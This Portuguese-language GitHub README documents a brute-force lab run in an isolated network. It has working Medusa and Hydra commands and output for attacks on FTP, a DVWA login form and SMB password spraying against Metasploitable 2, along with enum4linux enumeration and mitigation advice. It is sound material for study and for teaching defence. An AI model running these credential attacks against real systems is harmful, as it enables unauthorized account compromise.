# ataque-bruteforce
# Laboratório de Ataques de Força Bruta com Medusa e Hydra (Kali Linux + Metasploitable 2 + DVWA)

Projeto prático de segurança ofensiva, feito em ambiente **controlado e isolado** (rede host-only, sem acesso à internet), com o objetivo de estudar ataques de força bruta em diferentes serviços (FTP, formulário web e SMB) e entender as medidas de mitigação correspondentes.

> ⚠️ **Aviso legal e ético:** todos os testes aqui descritos foram realizados exclusivamente contra máquinas virtuais propositalmente vulneráveis (Metasploitable 2 e DVWA), em uma rede host-only isolada, sem conexão com sistemas de terceiros. Este material tem finalidade **exclusivamente educacional**. Realizar ataques de força bruta contra sistemas reais sem autorização expressa é crime (Lei 12.737/2012 e Lei 14.155/2021 no Brasil, e legislações equivalentes em outros países).

---

## Sumário

- [Objetivo](#objetivo)
- [Ambiente de laboratório](#ambiente-de-laboratório)
- [1. Força bruta em FTP](#1-força-bruta-em-ftp)
- [2. Automação de tentativas no DVWA (Brute Force)](#2-automação-de-tentativas-no-dvwa-brute-force)
- [3. Password Spraying em SMB com enumeração de usuários](#3-password-spraying-em-smb-com-enumeração-de-usuários)
- [Wordlists utilizadas](#wordlists-utilizadas)
- [Recomendações de mitigação](#recomendações-de-mitigação)
- [Aprendizados técnicos](#aprendizados-técnicos)
- [Estrutura do repositório](#estrutura-do-repositório)

---

## Objetivo

Simular, em ambiente de laboratório, três cenários de ataque de força bruta contra serviços comuns em infraestruturas corporativas, utilizando o **Kali Linux** como máquina atacante e as ferramentas **Medusa** e **Hydra**:

1. Autenticação em **FTP**;
2. Autenticação em **formulário web** (DVWA);
3. **Password spraying** em **SMB**, precedido de enumeração de usuários.

---

## Ambiente de laboratório

| Item | Detalhe |
|---|---|
| Hipervisor | Oracle VirtualBox |
| Máquina atacante | Kali Linux 2026.3 (amd64) — IP `192.168.56.102` |
| Máquina alvo | Metasploitable 2 (Ubuntu 8.04, vulnerável por padrão) — IP `192.168.56.101` |
| Rede | Host-only (`vboxnet0`), isolada da internet e da rede local |
| Credenciais padrão do alvo | `msfadmin` / `msfadmin` |

### Topologia

```
[ Kali Linux ]  <---- vboxnet0 (host-only) ---->  [ Metasploitable 2 ]
192.168.56.102                                      192.168.56.101
   atacante                                         alvo vulnerável
```

### Passos de configuração

1. Criação de duas VMs no VirtualBox (Kali e Metasploitable 2);
2. Configuração de rede host-only em ambas as VMs, garantindo isolamento da rede real;
3. Validação de conectividade:
   ```bash
   ping -c 3 192.168.56.101
   ```
4. Varredura inicial de portas e serviços:
   ```bash
   nmap -sV -p 21,22,80,139,445 192.168.56.101
   ```
   > Atenção à sintaxe: a flag de detecção de versão é `-sV` (maiúsculo), não `-sv`.

---

## 1. Força bruta em FTP

**Serviço alvo:** `vsftpd 2.3.4` (porta 21), presente por padrão no Metasploitable 2.

### Comando utilizado

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > user.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt

medusa -h 192.168.56.101 -U user.txt -P pass.txt -M ftp -t 6
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo com lista de usuários |
| `-P` | Arquivo com lista de senhas |
| `-M` | Módulo/serviço (`ftp`) |
| `-t` | Número de tentativas simultâneas (threads) |

### Resultado

```
2026-12-19 18:17:58 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

O Medusa encontrou a credencial válida **`msfadmin:msfadmin`**, confirmando o acesso com credencial padrão permitido pelo serviço.

### Validação do acesso

```bash
ftp 192.168.56.101
# usuário: msfadmin / senha: msfadmin
```

Um teste de controle também foi feito propositalmente com a credencial `123` (usuário inexistente), que corretamente retornou `530 Login incorrect`, confirmando que o serviço distingue tentativas válidas de inválidas.

---

## 2. Automação de tentativas no DVWA (Brute Force)

**Serviço alvo:** módulo "Brute Force" do DVWA, nível de segurança **Low**, instalado no Metasploitable 2 (`http://192.168.56.101/dvwa/`).

### Preparação

1. Login manual no DVWA (`admin` / `password`);
2. **DVWA Security → Low → Submit** (no nível *High* existe token anti-CSRF que muda a cada página, inviabilizando o ataque automatizado simples);
3. Captura do cookie de sessão `PHPSESSID` via F12 → Storage/Application → Cookies, estando na página **Brute Force**.

### ⚠️ Dificuldades técnicas encontradas (parte importante da aprendizagem)

**Tentativa 1 — Medusa com módulo `http` genérico:**
```bash
medusa -h 192.168.56.101 -U user.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```
Resultado: `WARNING: Invalid method: PAGE/FORM/FAIL`, seguido de **16 de 16 tentativas marcadas como [SUCCESS]**. O módulo `http` do Medusa não usa essa sintaxe de opções, então nenhum parâmetro foi de fato interpretado, e o ataque virou um **falso positivo total**: toda combinação foi aceita porque a ferramenta nunca checou a resposta do servidor corretamente.

**Tentativa 2 — Hydra com `http-post-form`:**
```bash
hydra -L user.txt -P pass.txt -V 192.168.56.101 http-post-form \
"/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=<cookie>; security=low:F=Username and/or password incorrect"
```
Resultado: novamente **16 de 16 "sucessos"**, incluindo uma senha propositalmente errada testada isoladamente (`admin:senhaerrada999`), também marcada como válida.

**Diagnóstico (via `-d`, modo debug):** inspecionando o HTML retornado pelo servidor, identificamos que o formulário de Brute Force do DVWA é declarado como:
```html
<form action="#" method="GET">
```
Ou seja, **o formulário usa o método GET**, mas o Hydra estava enviando os dados via **POST**. Como o PHP do DVWA lê os parâmetros em `$_GET`, o servidor nunca recebia usuário/senha de fato, sempre devolvia a página de login "limpa" (sem a string de falha configurada), e o Hydra interpretava a ausência dessa string como sucesso — um **falso positivo sistemático**, não uma falha de segurança real do DVWA.

### Comando final correto

```bash
hydra -L user.txt -P pass.txt -V 192.168.56.101 http-get-form \
"/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=<cookie>; security=low:F=Username and/or password incorrect"
```

A única mudança foi usar o módulo **`http-get-form`** em vez de `http-post-form`, compatível com o método real do formulário.

### Resultado final (correto)

```
[80][http-get-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

Apenas **1 de 16 combinações** foi aceita — a credencial padrão real do DVWA, **`admin:password`** — confirmando que, desta vez, o ataque testou o formulário corretamente.

> **Nota:** no nível de segurança "Low", o DVWA não implementa nenhum tipo de limitação de tentativas (rate limiting), CAPTCHA ou bloqueio de conta, o que permite que o ataque seja concluído rapidamente assim que configurado corretamente.

---

## 3. Password Spraying em SMB com enumeração de usuários

**Serviço alvo:** Samba 3.0.20-Debian (portas 139/445) no Metasploitable 2.

### Etapa 1 — Enumeração de usuários

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

Resultados obtidos:
- Workgroup: `WORKGROUP`
- Sessão nula permitida: `Server allows sessions using username '', password ''`
- **34 usuários locais enumerados** via listagem direta de contas (`games`, `nobody`, `root`, `msfadmin`, `postgres`, `mysql`, `ftp`, `sshd`, entre outros);
- Confirmação via **RID cycling** (RIDs 500–550, 1000–1050), retornando usuários e grupos do domínio local;
- Shares identificados: `print$`, `tmp` (acessível, com listagem permitida), `opt`, `IPC$`, `ADMIN$`;
- Política de senha: comprimento mínimo de **5 caracteres**, complexidade **desabilitada**, sem limite de tentativas de login (`Account Lockout Threshold: None`).

### Etapa 2 — Password Spraying

Diferente do brute force tradicional (muitas senhas contra um usuário), o **spraying** testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta:

```bash
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Resultado

```
2026-12-19 18:06:29 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A credencial **`msfadmin:msfadmin`** foi validada com acesso administrativo ao compartilhamento `ADMIN$`.

### Validação do acesso

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk      
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
```

O acesso autenticado revelou inclusive um compartilhamento adicional (`msfadmin`, diretório home do usuário) que não era visível na enumeração anônima, confirmando o impacto real de uma credencial comprometida.

---

## Wordlists utilizadas

As wordlists usadas neste laboratório são propositalmente pequenas e simples (ambiente de estudo), representando credenciais fracas/padrão comuns em sistemas mal configurados:

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt) — `user`, `msfadmin`, `admin`, `root`
- [`wordlists/senhas.txt`](wordlists/senhas.txt) — `123456`, `password`, `qwerty`, `msfadmin`

Em um cenário profissional de auditoria, listas maiores e mais realistas seriam utilizadas, como `rockyou.txt` (já incluída no Kali Linux em `/usr/share/wordlists/`).

---

## Recomendações de mitigação

| Vulnerabilidade observada | Recomendação |
|---|---|
| Senhas fracas e padrão (`msfadmin:msfadmin`, `admin:password`) | Política de senhas fortes; troca obrigatória de credenciais padrão em qualquer instalação |
| Sem limite de tentativas de login (FTP, DVWA, SMB) | Implementar *rate limiting* e bloqueio temporário de conta após N tentativas (account lockout) — no SMB testado, `Account Lockout Threshold: None` |
| Sem CAPTCHA ou MFA no formulário web | Adicionar CAPTCHA e autenticação multifator (MFA), especialmente em painéis administrativos |
| Enumeração de usuários via SMB (sessão nula / RID cycling) | Restringir sessões nulas (`restrict anonymous = 2`), desabilitar SMBv1, segmentar a rede |
| Complexidade de senha desabilitada (`Password Complexity: Disabled`) | Exigir política mínima de complexidade e comprimento (mínimo 12+ caracteres) |
| Ausência de monitoramento | Configurar alertas em SIEM/IDS para múltiplas tentativas de autenticação falhas em curto intervalo |
| Serviços desnecessários expostos (FTP, Samba antigo) | Reduzir a superfície de ataque, desligando serviços legados quando não forem estritamente necessários |

---

## Aprendizados técnicos

- Ataques de força bruta e password spraying exploram, acima de tudo, **falhas de política de senha e ausência de controles de limitação de tentativas**, não vulnerabilidades técnicas complexas;
- **Falsos positivos são um risco real em automação de pentest**: durante os testes no DVWA, dois erros de configuração (sintaxe incorreta do módulo `http` do Medusa, e uso de `http-post-form` em um formulário que na verdade usa `GET`) fizeram a ferramenta marcar **100% das tentativas como válidas**, inclusive uma senha propositalmente incorreta usada como controle;
- A forma de detectar e corrigir esse problema foi **inspecionar a resposta HTTP crua** (`-d` no Hydra) e confirmar no HTML do formulário (`<form method="GET">`) qual método a aplicação realmente usa — uma lição de que **o resultado de uma ferramenta automatizada deve sempre ser validado manualmente**, nunca aceito às cegas;
- O **password spraying** é uma técnica mais furtiva que o brute force tradicional, pois evita bloqueios de conta ao distribuir poucas tentativas entre muitos usuários;
- A enumeração prévia (nmap, enum4linux) é tão importante quanto o ataque em si: sem saber usuários válidos e o comportamento exato do serviço/aplicação, a força bruta é ineficiente ou, como demonstrado, pode gerar resultados completamente enganosos;
- Controles simples (rate limiting, MFA, política de senha, segmentação de rede, desabilitar sessões nulas SMB) eliminam a maior parte do risco demonstrado neste laboratório.

---

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
├── scripts/
│   ├── 01_ftp_bruteforce.sh
│   ├── 02_dvwa_bruteforce.sh
│   └── 03_smb_spraying.sh
└── images/
    └── (capturas de tela do processo, opcional)
```

---

## Ambiente e ferramentas

- Oracle VirtualBox
- Kali Linux 2026.3
- Metasploitable 2
- DVWA (Damn Vulnerable Web Application) v1.0.7
- Medusa v2.3
- Hydra v9.7
- Nmap
- enum4linux
